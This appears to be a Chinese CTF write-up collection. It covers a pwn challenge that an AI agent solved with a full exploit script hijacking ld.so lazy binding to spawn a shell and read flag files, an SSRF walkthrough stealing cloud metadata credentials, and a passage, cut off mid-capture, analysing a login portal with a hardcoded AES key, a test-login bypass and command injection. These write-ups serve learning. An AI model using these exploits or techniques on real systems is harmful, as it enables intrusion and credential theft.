> 开发到一半人跑了，只留下一个能跑的程序 —— 和一个说不上来的手感。

---

#### 解题过程

##### 1.我的话语

这道题是A2，AI一把嗦。

我觉得这题的出题动机挺好的，我还以为初赛见不到A2的题呢，A2这个设定也很好，不受限。

AI已经达到了无人区，AI安全已经是不可避免的趋势了，这要求我们不仅要自身实力够硬，还要会用AI做安全，有能力获取高级的AI模型，知道AI的能力的边界在哪，知道AI做这一道题目需要我们提供哪些资源它才能做的出做的快等

所以，这题我会将题解的重点放在怎么最大化AI做这题的能力上。

##### 2. Kali操作系统

这题的pwn文件是Linux编译的64位ELF可执行文件

所以我们需要使用Linux操作系统，这里强烈建议用Kali，AI才能调用更多的工具

##### 3. Trae-CN

网上的AI工具繁杂，有人觉得Workbody好用，有人觉得纯血的DS桌面版好用，有人用GPT性价比高，有人冒着风险用克劳德，甚至有人用豆包包。

我这里推荐各位工程师们用Trae-CN呀，首先GPT和克劳德桌面版肯定是好用的，但是现在管控很严，你很难搞到手，如果你有能力搞到手的话肯定更好，然后再说Workbody，它不适合做安全只能这么说。Trae-CN可以说是好搞到手，免费额度多，好用。

##### 4. 环境搭建

因为这题有pwn有libc有ld，所以我们要先帮AI得到整合文件，dump出**pwn_patched**

```shell
pwninit --bin pwn --libc ./libc* --ld ./ld*
```

这里工具，依赖自己下呀

然后就是题目的远程容器，我们要在Linux下**WebSocketX**然后开启容器

```shell
题目容器: 127.0.0.1:8080
```

然后用Trae-CN打开题目文件夹

Trae-CN选**Deepseek-V4.1-Flash**，各种模型的优势自己了解，有区别的

**思考开极高，上下文选Max，开启SOLE模式**

Trae-CN不会自己找环境，kali默认需要venv环境，所以我们要直接告诉AI环境

```shell
环境可用: source ~/.venv/bin/activate
```

然后选择文件夹到输入框，不然AI很容易忽略当前文件夹，直接去连远程分析，后面再看当前文件夹，很浪费时间

```shell
@./pwn
```

然后就是提示词，这里越简单越短就可用了我觉得，因为我也是很会写提示词

##### 5. 提示词

```shell
@./pwn
帮我获得flag
环境可用: source ~/.venv/bin/activate
题目容器: 127.0.0.1:8080
```

##### 6. AI解题脚本

```python
#!/usr/bin/env python3
# bytepad exploit
#
# Vulnerability: poke() calls read_line(buf, 0x60) with a 0x28-byte stack
# buffer -> stack overflow guarded by a canary. The canary lives in TLS which
# is not reachable, so instead we abuse the other primitive: peek()/poke()
# give a 6-byte read/write at g_pad+offset, where g_pad is an anonymous mmap
# that ends up right below the loader mappings.  ld.so is therefore at a
# fixed offset from g_pad and its writable data (including the main
# executable's link_map) can be rewritten.
#
# Plan:
#   1. leak g_pad via the _rtld_global_ro self-relocation inside ld.so
#   2. find the main link_map via _rtld_global._dl_ns[0]._ns_loaded
#   3. forge DT_STRTAB/DT_SYMTAB/DT_JMPREL entries in g_pad, point the
#      link_map's l_info at them, zero l_nbuckets (skip main map in lookup)
#      and l_info[VERSYM] (skip version checks)
#   4. trigger the canary failure: __stack_chk_fail is still lazily bound,
#      the resolver resolves "system" from the forged symtab and calls
#      system(rdi) where rdi is strncpy's destination ("sh;sh;")
#
# Usage:
#   python3 solve.py PORT=41519
#   python3 solve.py LOCAL
from pwn import *

context.log_level = 'info'
context.binary = ELF('./pwn_patched')

HOST = args.HOST or '127.0.0.1'
PORT = int(args.PORT or 41519)

MENU = b'1) append  2) show  3) wipe  4) peek  5) poke  6) quit'
SUF = b'\n' + MENU + b'\nchoice: '

LD_LEAK_VADDR = 0x39e10   # _rtld_global_ro relocation -> ld_base + 0xfbc0
LD_LEAK_ADD = 0xfbc0
RTG_VADDR = 0x3a040       # _rtld_global

LM_DYN_STRTAB = 0x68
LM_DYN_SYMTAB = 0x70
LM_DYN_JMPREL = 0xf8
LM_VERSYM = 0x1d0
LM_NBUCKETS = 0x2f4
LM_FLAGS = 0x31e

TRIG_OFF = 0x1800


class Bytepad:
    def __init__(self, r):
        self.r = r
        self.r.recvuntil(b'choice: ')

    def batch_peek(self, offs):
        self.r.send(b''.join(b'4\n' + str(o).encode() + b'\n' for o in offs))
        buf = b''
        for _ in offs:
            buf += self.r.recvuntil(b'choice: ')
        res = []
        pos = 0
        for _ in offs:
            i = buf.find(b'bytes: ', pos)
            if i < 0:
                raise EOFError('peek desync')
            st = i + 7
            j = buf.find(SUF, st)
            body = buf[st:j]
            if len(body) not in (0, 6):
                raise EOFError('peek bad body')
            res.append(body if len(body) == 6 else None)
            pos = j + len(SUF)
        return res

    def read(self, off, n):
        chunks = list(range(off, off + n, 6))
        bodies = self.batch_peek(chunks)
        out = b''
        for b in bodies:
            out += b'\x00' * 6 if b is None else b
        return out[:n]

    def readq(self, off):
        return u64(self.read(off, 8))

    def poke6(self, off, data):
        assert 0 < len(data) <= 6 and b'\n' not in data
        self.r.sendline(b'5')
        self.r.recvuntil(b'offset: ')
        self.r.sendline(str(off).encode())
        self.r.recvuntil(b'note: ')
        self.r.send(data + b'\n')
        self.r.recvuntil(b'choice: ')

    def poke(self, off, data):
        for i in range(0, len(data), 6):
            self.poke6(off + i, data[i:i+6])

    def append(self, data):
        self.r.sendline(b'1')
        self.r.recvuntil(b'line: ')
        self.r.send(data + b'\n')
        self.r.recvuntil(b'choice: ')

    def trigger(self, off, payload):
        self.r.sendline(b'5')
        self.r.recvuntil(b'offset: ')
        self.r.sendline(str(off).encode())
        self.r.recvuntil(b'note: ')
        self.r.send(payload)


def find_ld_off(bp):
    """Locate the real ld.so base offset from g_pad.

    There are several ELF headers in reachable memory (vdso, and a copy of an
    ELF header inside ld.so's rodata), so validate each candidate with the
    _rtld_global_ro self-relocation and _rtld_global.
    """
    pages = list(range(0x1000, 0x40000, 0x1000))
    bodies = bp.batch_peek(pages)
    for p, b in zip(pages, bodies):
        if b is None or b[:4] != b'\x7fELF':
            continue
        v = bp.readq(p + LD_LEAK_VADDR)
        if v == 0:
            continue
        ld = v - LD_LEAK_ADD
        gp = ld - p
        if gp & 0xfff or gp <= 0 or ld <= gp:
            continue
        try:
            ns = bp.readq(p + RTG_VADDR)
            if not (8 <= ns - gp <= 0xffffffe):
                continue
            if not (0x30000 <= ns - ld <= 0x50000):
                continue
            l_addr = bp.readq(ns - gp)
        except Exception:
            continue
        if l_addr and l_addr & 0xfff == 0:
            return p
    raise EOFError('ld.so base not found')


def build_fake(gp, l_addr, relative):
    strtab = b'system\x00'
    sym0 = p32(0) + b'\x12\x00' + p16(1) + p64(0) + p64(0)
    rela = p64(0x4040) + p64(7) + p64(0)
    base = l_addr if relative else 0
    dyn_str = p64(5) + p64(gp + 0x00 - base)
    dyn_sym = p64(6) + p64(gp + 0x20 - base)
    dyn_jmp = p64(23) + p64(gp + 0x40 - 0x78 - base)
    blob = strtab.ljust(0x20, b'\x00')
    blob += sym0.ljust(0x20, b'\x00')
    blob += rela.ljust(0x20, b'\x00')
    blob += dyn_str + dyn_sym + dyn_jmp
    return blob


def exploit(r):
    bp = Bytepad(r)

    ld_off = find_ld_off(bp)
    log.info('ld.so at g_pad+%#x', ld_off)

    v = bp.readq(ld_off + LD_LEAK_VADDR)
    ld = v - LD_LEAK_ADD
    gp = ld - ld_off
    log.info('ld_base=%#x g_pad=%#x', ld, gp)
    if gp & 0xfff:
        raise EOFError('bad g_pad leak')

    lm = bp.readq(ld_off + RTG_VADDR)
    if not (8 <= lm - gp <= 0xffffffe):
        raise EOFError('bad link_map')
    l_addr = bp.readq(lm - gp)
    flags = bp.read(lm - gp + LM_FLAGS, 1)[0]
    log.info('main link_map=%#x l_addr=%#x flags=%#x', lm, l_addr, flags)

    blob = build_fake(gp, l_addr, bool(flags & 0x20))
    if b'\n' in blob:
        log.warning('newline in forged data, retrying')
        return False
    bp.append(blob)

    writes = [
        (LM_DYN_STRTAB, p64(gp + 0x60)),
        (LM_DYN_SYMTAB, p64(gp + 0x70)),
        (LM_DYN_JMPREL, p64(gp + 0x80)),
        (LM_VERSYM, p64(0)),
        (LM_NBUCKETS, p32(0) + b'\x00' * 4),
    ]
    for off, val in writes:
        if b'\n' in val:
            log.warning('newline in link_map write, retrying')
            return False
        bp.poke(lm - gp + off, val)
    log.info('link_map hijacked, triggering resolver')

    # overflow stack: canary check fails -> __stack_chk_fail lazy resolution.
    # strncpy(dst=gp+TRIG_OFF, note, 6) returns rdi=dst when the first 6 source
    # bytes contain no NUL.  "sh;sh;" is a valid command at both dst and dst+3
    # (offset 3 gives "sh;"), so it survives either strncpy return path.
    payload = b'sh;sh;' + b'A' * (0x28 - 6)
    payload += p64(0x4141414141414141)
    payload += b'B' * (0x60 - 0x28 - 8)
    assert len(payload) == 0x60 and b'\n' not in payload
    bp.trigger(TRIG_OFF, payload)

    time.sleep(0.3)
    r.sendline(b'echo PWNED; id; ls -la /; ls -la; '
               b'cat /flag /flag.txt /home/*/flag* /root/flag* 2>/dev/null')
    try:
        out = r.recvrepeat(2.0)
        print(out.decode(errors='replace'))
    except Exception as e:
        log.warning('recv: %r', e)
    return True


def main():
    if args.LOCAL:
        r = process(['./pwn_patched'])
        try:
            exploit(r)
        except EOFError as e:
            log.failure('local: %r', e)
        r.interactive()
        return

    for attempt in range(8):
        r = None
        try:
            r = remote(HOST, PORT)
            if exploit(r):
                r.interactive()
                return
        except EOFError as e:
            log.warning('attempt %d failed: %r', attempt, e)
        finally:
            if r is not None:
                r.close()
    log.failure('could not exploit remote')


if __name__ == '__main__':
    main()
```

```shell
flag{bba9409f-7e2e-49b6-8f92-be573867284e}
```

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{bba9409f-7e2e-49b6-8f92-be573867284e}
```

---

#### 补充AI题解

> # 便笺 / bytepad Writeup
>
> ## 0. 环境
>
> | 项     | 值                                                           |
> | ------ | ------------------------------------------------------------ |
> | 二进制 | `pwn` / `pwn_patched`（同 BuildID，patched 仅换了 `./ld-linux-x86-64.so.2`） |
> | 保护   | PIE、Canary、NX、Partial RELRO                               |
> | 库     | Ubuntu GLIBC 2.35-0ubuntu3.15（`libc.so.6`、`ld-linux-x86-64.so.2`） |
> | 远端   | `127.0.0.1:41519`（实例会变；脚本用 `PORT=` 传入）           |
>
> ## 1. 漏洞
>
> `setup()`：
>
> ```c
> g_pad = mmap(NULL, 0x2000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
> memset(g_pad, 0, 0x2000);
> ```
>
> 菜单功能（`g_len <= 0x1fff`）：
>
> - `append`：`read_line(g_pad + g_len, 0x2000 - g_len)`，无越界。
> - `peek(off)`：`write(1, g_pad + off, 6)`，`off ∈ [8, 0x0ffffffe]`。
> - `poke(off)`：`strncpy(g_pad + off, note, 6)`，其中 note 由 `read_line(buf, 0x60)` 读入一个 **0x28 字节栈缓冲区**。
>
> 两个关键点：
>
> 1. `poke` 有栈溢出，但受 canary 保护。
> 2. `peek` 的 `write` 对非法地址只返回 `EFAULT`，**不会崩溃**，因此可以安全地批量探测/扫描；`poke` 写非法地址会 SIGSEGV。
>
> canary 在 TLS（`fs:0x28`），而 TLS 不在 `g_pad + [8, 0xfffffffe]` 可达范围内（实测整个 256MB 窗口除 loader 映射外无其他映射），所以不走泄露 canary 的常规路线，改为**任意相对读写 + 劫持 ld.so 延迟绑定**。
>
> ## 2. 内存布局
>
> `g_pad` 的匿名 mmap 恰好紧贴 loader 映射下方，相对偏移稳定：
>
> ```
> g_pad + 0x0000  g_pad 缓冲区（0x2000）
> g_pad + 0x2000  loader 分配区（link_map/名字等）
> g_pad + 0x6000  vvar
> g_pad + 0xa000  vdso（ELF 头）
> g_pad + 0xc000  ld.so（远端布局；本地为 0xf000）
> g_pad + 0x38000 ld.so .rodata 里还有一个 ELF 头（探测干扰项）
> ```
>
> 脚本会扫描 ELF 页并用 `_rtld_global_ro` 重定位与 `_rtld_global` 校验，自动确定 ld 基址相对偏移，因此本地/远端通用。
>
> ### 2.1 泄漏 g_pad
>
> `ld.so + 0x39e10` 处是 `_rtld_global_ro` 的 `R_X86_64_RELATIVE` 重定位，加载后值为 `ld_base + 0xfbc0`：
>
> ```python
> v  = readq(ld_off + 0x39e10)
> ld = v - 0xfbc0
> gp = ld - ld_off          # g_pad 绝对地址
> ```
>
> ### 2.2 找主程序 link_map
>
> `ld.so + 0x3a040` 是 `_rtld_global`，首字段 `_dl_ns[0]._ns_loaded` 即主程序 `link_map` 地址：
>
> ```python
> lm = readq(ld_off + 0x3a040)
> l_addr = readq(lm - gp)   # PIE base
> ```
>
> `struct link_map`（glibc 2.35 x86_64）关键偏移：
>
> | 字段                            | 偏移               |
> | ------------------------------- | ------------------ |
> | `l_addr`                        | `0x00`             |
> | `l_info[]` 起始                 | `0x40`             |
> | `l_info[DT_STRTAB]`（tag 5）    | `0x68`             |
> | `l_info[DT_SYMTAB]`（tag 6）    | `0x70`             |
> | `l_info[DT_JMPREL]`（tag 23）   | `0xf8`             |
> | `l_info[VERSYM]`（索引 50）     | `0x1d0`            |
> | `l_nbuckets`                    | `0x2f4`            |
> | `.dynamic` 是否已就地重定位标志 | `0x31e` bit `0x20` |
>
> > 主程序的 `.dynamic` 在加载时被 loader 就地改写为绝对地址。若 `lm+0x31e & 0x20 == 0`，`D_PTR` 直接使用 `d_ptr`（脚本据此在绝对/相对两种语义间自适应）。
>
> ## 3. 伪造延迟绑定
>
> 目标：让 `__stack_chk_fail@plt`（`.rela.plt` 索引 5）首次解析为 libc `system`。
>
> 在 `g_pad` 布置（`append` 一次写入）：
>
> ```
> 0x00: "system\0"                         fake strtab
> 0x20: Elf64_Sym  st_name=0, st_info=0x12, st_other=0, st_shndx=1
> 0x40: Elf64_Rela r_offset=0x4040, r_info=7, r_addend=0
> 0x60: Elf64_Dyn  tag=5  (DT_STRTAB)  d_ptr = gp+0x00
> 0x70: Elf64_Dyn  tag=6  (DT_SYMTAB)  d_ptr = gp+0x20
> 0x80: Elf64_Dyn  tag=23 (DT_JMPREL)  d_ptr = gp+0x40 - 5*24
> ```
>
> x86_64 上 `reloc_offset(index) = index * sizeof(Rela)`，所以索引 5 要减去 `0x78`。
>
> 改写 `link_map`（每次 `poke` 写 6 字节）：
>
> ```
> lm+0x68 (DT_STRTAB) = gp+0x60
> lm+0x70 (DT_SYMTAB) = gp+0x70
> lm+0xf8 (DT_JMPREL) = gp+0x80
> lm+0x1d0 (VERSYM)   = 0        # 跳过版本校验
> lm+0x2f4 (nbuckets) = 0        # do_lookup_x 直接跳过主程序
> ```
>
> `l_nbuckets == 0` 时 `do_lookup_x` 直接 `continue`，符号查找会落到 libc 的真实 GNU hash 表，命中 `system`，解析结果写回 `r_offset` 指向的 `PIE+0x4040`（`__stack_chk_fail` 的 GOT，Partial RELRO 可写），并跳转到 `system`。
>
> ## 4. 触发与 rdi
>
> `poke` 的 `read_line(buf, 0x60)` 溢出到 canary → `__stack_chk_fail@plt` → 上述伪造解析 → `system(rdi)`。
>
> `rdi` 来自调用前 `strncpy(dst, note, 6)` 的残留返回值。远端 CPU 选择 `__strncpy_avx2`（libc+0x19f100），其行为：
>
> | 源前 6 字节 | 返回时 `rdi`                                     |
> | ----------- | ------------------------------------------------ |
> | 含 `\0`     | `dst+3`（零填充路径 `0x19f7f0`，`rdi` 不再前进） |
> | 无 `\0`     | `dst`（拷贝路径 `0x19f730`，`rdi` 不变）         |
>
> 因此触发 note 前 6 字节取无 NUL 的 `sh;sh;`：
>
> - `rdi == dst` → `system("sh;sh;")` 起 shell；
> - 即使实现返回 `dst+3` → `system("sh;")` 也能起 shell。
>
> 完整 0x60 字节 payload（不含换行）：
>
> ```python
> payload  = b"sh;sh;"                    # strncpy 写到 g_pad+0x1800
> payload += b"A" * (0x28 - 6)            # 填到 canary
> payload += p64(0x4141414141414141)      # 错误 canary，触发 __stack_chk_fail
> payload += b"B" * (0x60 - 0x28 - 8)
> ```
>
> `g_pad+0x1800` 位于未写过的零区，`strncpy` 写 6 字节后 `dst[6]=0`，字符串合法。
>
> ## 5. 复现
>
> ```bash
> source ~/.venv/bin/activate
> cd /home/kali/Desktop/ctf/pwn/hardpwn
> python3 solve.py PORT=41519     # 远端
> python3 solve.py LOCAL          # 本地 pwn_patched
> ```
>
> 脚本要点：
>
> - 批量流水线发送 `4\n<off>\n`，用 `write` 的 EFAULT 安全扫描映射，速度快且不炸进程。
> - 所有伪造数据/写入值若含换行 `0x0a` 会自动重连重试（`read_line` 以换行截断）。
> - 注意：触发失败会让远端服务进程崩溃，实例可能直接失效，需要重新部署。
>
> 实测输出（节选）：
>
> ```
> -r--------    1 ctf    ctf       42 ... flag
> flag{bba9409f-7e2e-49b6-8f92-be573867284e}
> ```
>
> ## 6. Flag
>
> ```
> flag{bba9409f-7e2e-49b6-8f92-be573867284e}
> ```



## Web



### ssrfmeta【新生专属】（probie）

#### 题目介绍

> **Author:** Huxil
> **Difficulty:** Normal
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> important step of Penetration Testing

---

#### 解题过程

##### 1. 查看题目

```html
http://127.0.0.1:2171/api/preview?url=https://www.baidu.com/
```

```shell
{"object":"http://127.0.0.1:2171/oss/files/e65068b78f20","size":227}
```

访问`http://127.0.0.1:2171/oss/files/e65068b78f20`

```html
<html>
<head>
	<script>
		location.replace(location.href.replace("https://","http://"));
	</script>
</head>
<body>
	<noscript><meta http-equiv="refresh" content="0;url=http://www.baidu.com/"></noscript>
</body>
</html>
```

**分析**

- 题目接收我们传入的网址，抓取内容，然后存入/oss/files/<hash>中
- 这道题目我试过了命令注入、反弹shell、file:///协议等方法，最终发现都不行
- 然后我查找一下相关资料
- oss是云服务存储的意思，那么它本地很有可能存在其他的云服务
- 优先访问`127.0.0.1:8080`、`127.0.0.1:8081`、`127.0.0.1:8082`

##### 2. 访问内网

**127.0.0.1:8080**

```shell
题目
```

**127.0.0.1:8081**

```shell
<h1>STS</h1><p>POST /assume-role with {"accessKeyId":"...","secretAccessKey":"..."}</p>
```

**分析**

- 这里提示我们要用**json格式**带上**accessKeyId**和**secretAccessKey**用**POST**访问**/assume-role**路由

**127.0.0.1:8082**

```shell
<h1>ctf-assets</h1><p>Objects:</p><ul><li>flag (private)</li><li>files/058c768001ce (87 bytes)</li><li>files/07affa81581c (142 bytes)
```

**分析**

- 这里存的是我们访问的网页内容
- flag在/oss/flag但是我们现在没权限访问它

到这里思路又断了，继续查找资料

云服务通常都有一个默认内网网址：http://169.254.169.254/，其中/latest/meta-data/存了它的数据源

让我们测测这个

##### 3. 继续测试内网

```shell
http://127.0.0.1:2171/api/preview?url=http://169.254.169.254/latest/meta-data/
```

```shell
iam/
```

```shell
http://127.0.0.1:2171/api/preview?url=http://169.254.169.254/latest/meta-data/latest/meta-data/iam/
```

```
security-credentials/
```

```shell
http://127.0.0.1:2171/api/preview?url=http://169.254.169.254/latest/meta-data/latest/meta-data/iam/security-credentials
```

```shell
ctf-role
```

```shell
http://127.0.0.1:2171/api/preview?url=http://169.254.169.254/latest/meta-data/latest/meta-data/iam/security-credentials/ctf-role
```

```shell
{
  "Code": "Success",
  "LastUpdated": "2026-11-06T00:00:00Z",
  "Type": "AWS-HMAC",
  "AccessKeyId": "REDACTED_AKID",
  "SecretAccessKey": "REDACTED_SK",
  "Token": "d0654c1642bb66ed69e573c3d771e000",
  "Expiration": "2030-01-01T00:00:00Z",
  "ServiceEndpoints": {
    "sts": "/sts",
    "oss": "/oss"
  }
}
```

**分析**

- 拿到了**AccessKeyId**和**SecretAccessKey**了
- sts在/sts，oss在/oss

还记得我们要用**json格式**带上**accessKeyId**和**secretAccessKey**用**POST**访问**/assume-role**路由吗

继续吧

##### 4. 继续渗透测试

```shell
http://127.0.0.1:2171/sts/assume-role
POST {"accessKeyId": "REDACTED_AKID", "secretAccessKey": "REDACTED_SK"}
```

```shell
{"ticket": "eyJzY29wZSI6ImZsYWciLCJleHAiOjE3OTQ2NDg2MDB9.PfRzZEyQU4PeV-WVZgqLBycAtt1H5D5rIedseG7NoWo", "expiresAt": 1794648600}
```

**分析**

- 拿到ticket了，可以访问/oss/flag了

##### 5. 获取答案

```shell
http://127.0.0.1:2171/oss/flag/?ticket=eyJzY29wZSI6ImZsYWciLCJleHAiOjE3OTQ2NDg2MDB9&expiresAt=1794648600
```

```shell
XSWCTF{1d4014e6-90ed-4df6-a4c2-6cc849a288f5}
```

---

#### 题目答案

##### Flag

```flag
XSWCTF{1d4014e6-90ed-4df6-a4c2-6cc849a288f5}
```

---

#### 补充知识

##### 知识导图

我 → LinkShot（SSRF）→ 内网 STS/OSS
                ↓
        169.254.169.254（云元数据）
                ↓
        拿到临时 Key → 换 ticket
                ↓
        /oss/flag?ticket=... → flag



### JS来了（probie）

#### 题目介绍

> **Author:** Huxil
> **Difficulty:** Normal
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> important step of Penetration Testing

---

#### 解题过程

##### 1. 查看题目

登录系统

`api.js`

```js
(function (global) {
  "use strict";

  var TOKEN_KEY = "portal_token";
  var USER_KEY = "portal_user";

  var LOGON_TYPE = { // 类型
    STANDARD: "STANDARD_PASSWORD_LOGON",
    TEST_NIL: "TEST_NIL_PASSWORD_LOGON"
  };

  function getToken() {
    return sessionStorage.getItem(TOKEN_KEY) || "";
  }

  function getUser() {
    try {
      return JSON.parse(sessionStorage.getItem(USER_KEY) || "null");
    } catch (e) {
      return null;
    }
  }

  function setSession(token, user) {
    sessionStorage.setItem(TOKEN_KEY, token);
    sessionStorage.setItem(USER_KEY, JSON.stringify(user));
  }

  function clearSession() {
    sessionStorage.removeItem(TOKEN_KEY);
    sessionStorage.removeItem(USER_KEY);
  }

  function randomHex(bytes) {
    var arr = new Uint8Array(bytes);
    if (global.crypto && global.crypto.getRandomValues) {
      global.crypto.getRandomValues(arr);
    } else {
      for (var i = 0; i < bytes; i++) {
        arr[i] = Math.floor(Math.random() * 256);
      }
    }
    return Array.prototype.map
      .call(arr, function (b) {
        return ("0" + b.toString(16)).slice(-2);
      })
      .join("");
  }

  function requestId() {
    return "req-" + randomHex(12);
  }

  function getDeviceId() {
    var key = "portal_device_id";
    var id = localStorage.getItem(key);
    if (!id) {
      id = "dev-" + randomHex(8);
      localStorage.setItem(key, id);
    }
    return id;
  }

  function buildEnvelope(username, password, type) {
    return {
      user: PortalCrypto.encrypt(username),
      password: PortalCrypto.encrypt(password),
      type: type,
      client_id: "js-portal-web",
      device_id: getDeviceId(),
      request_id: requestId(),
      timestamp: Date.now(),
      nonce: randomHex(16),
      remember: false,
      locale: "zh-CN",
      channel: "web"
    };
  }

  function parseJson(resp) {
    return resp.json().catch(function () {
      return {};
    });
  }

  async function request(path, options) {
    options = options || {};
    var headers = Object.assign({ "Content-Type": "application/json" }, options.headers || {});
    var token = getToken();
    if (token) {
      headers.Authorization = "Bearer " + token;
    }

    var resp;
    try {
      resp = await fetch(path, Object.assign({}, options, { headers: headers }));
    } catch (e) {
      throw new Error("网络连接失败");
    }

    var data = await parseJson(resp);
    if (resp.status === 401) {
      clearSession();
      if (location.hash.indexOf("#/login") !== 0) {
        location.hash = "#/login";
      }
      throw new Error(data.error || "登录已过期");
    }
    if (!resp.ok) {
      var err = new Error(data.error || "请求失败");
      err.status = resp.status;
      throw err;
    }
    return data;
  }

  var api = {
    login: function (username, password) {
      return request("/api/auth/login", { // 登录
        method: "POST",
        body: JSON.stringify(buildEnvelope(username, password, LOGON_TYPE.STANDARD))
      });
    },

    qaLogon: function (username) {
      return request("/api/auth/login", { // 登录
        method: "POST",
        body: JSON.stringify(buildEnvelope(username, "nil", LOGON_TYPE.TEST_NIL))
      });
    },

    me: function () {
      return request("/api/me");
    },

    contacts: function () {
      return request("/api/contacts"); // 联系人列表
    },

    announcements: function () {
      return request("/api/announcements"); // 公告
    },

    rooms: function () {
      return request("/api/rooms"); // 房间？
    },

    bookRoom: function (payload) {
      return request("/api/rooms/book", {
        method: "POST",
        body: JSON.stringify(payload)
      });
    },

    adminOverview: function () {
      return request("/api/admin/overview"); // 总览
    },

    adminUsers: function () {
      return request("/api/admin/users"); // 用户
    },

    adminSettings: function () {
      return request("/api/admin/settings"); // 设置
    },

    adminSaveSettings: function (payload) {
      return request("/api/admin/settings", { // 设置
        method: "POST",
        body: JSON.stringify(payload)
      });
    },

    adminLogs: function () {
      return request("/api/admin/logs"); // 日志
    },

    ntpSync: function (server) {
      return request("/api/admin/ntp/sync", { // 同步
        method: "POST",
        body: JSON.stringify({ server: server }) // 这里存在命令注入
      });
    },

    downloadLog: async function (name) {
      var token = getToken();
      var resp = await fetch(
        "/api/admin/logs/download?name=" + encodeURIComponent(name), // 这里提供文件下载
        { headers: { Authorization: "Bearer " + token } } // 校验 token
      );
      if (resp.status === 401) {
        clearSession();
        location.hash = "#/login";
        throw new Error("登录已过期");
      }
      if (!resp.ok) {
        var data = await parseJson(resp);
        throw new Error(data.error || "下载失败");
      }
      var blob = await resp.blob();
      var url = URL.createObjectURL(blob);
      var a = document.createElement("a");
      a.href = url;
      a.download = name;
      document.body.appendChild(a);
      a.click();
      a.remove();
      setTimeout(function () {
        URL.revokeObjectURL(url);
      }, 1000);
    }
  };

  global.PortalSession = {
    getToken: getToken,
    getUser: getUser,
    setSession: setSession,
    clearSession: clearSession
  };
  global.PortalAPI = api;
})(window);
```

`crypto.js`

```js
(function (global) {
  "use strict";

  var AES_KEY = CryptoJS.enc.Utf8.parse("P0rtal@2025Key!!"); // 硬编码K
  var AES_IV = CryptoJS.enc.Utf8.parse("2025@PortalIV16!"); // 硬编码K

  function encrypt(value) {
    return CryptoJS.AES.encrypt(String(value), AES_KEY, {
      iv: AES_IV,
      mode: CryptoJS.mode.CBC,
      padding: CryptoJS.pad.Pkcs7
    }).toString();
  }

  function decrypt(value) {
    var bytes = CryptoJS.AES.decrypt(String(value), AES_KEY, {
      iv: AES_IV,
      mode: CryptoJS.mode.CBC,
      padding: CryptoJS.pad.Pkcs7
    });
    return bytes.toString(CryptoJS.enc.Utf8);
  }

  global.PortalCrypto = {
    encrypt: encrypt,
    decrypt: decrypt
  };
})(window);
```

`app.js`

```js
...
```

**分析**

- 这里有很多方法可用，我们选一条最简单的利用吧
- type将服务分为正式业务和测试业务，测试业务硬编码了密码**nil**，我们可用测试业务登录系统，然后得到普通用户的token
- 然后用普通token访问**/api/contacts**得到admin的用户名，AES加密一下admin用户名，因为它的AES加密逻辑硬编码了Key，再用测试业务登录，得到admin的token
- 然后用admin的token在**/api/admin/ntp/sync**进行命令注入copy一个flag
- 然后用**/api/admin/logs/download?name=**下载flag
- 以上思路有些不符合探索逻辑的透明性，是为了保证解题思路的连贯，实际上也是花了很长时间探索出来的，以下是具体的实现过程

##### 2. 抓包测试

我们先试着登录一下，抓一下包，看看包里都有什么

```shell
username: admin
password: 123456
```

```shell
Request URL
http://127.0.0.1:1588/api/auth/login
Request method
POST
Status code
401 UNAUTHORIZED
Remote address
127.0.0.1:1588
Referrer policy
strict-origin-when-cross-origin

POST
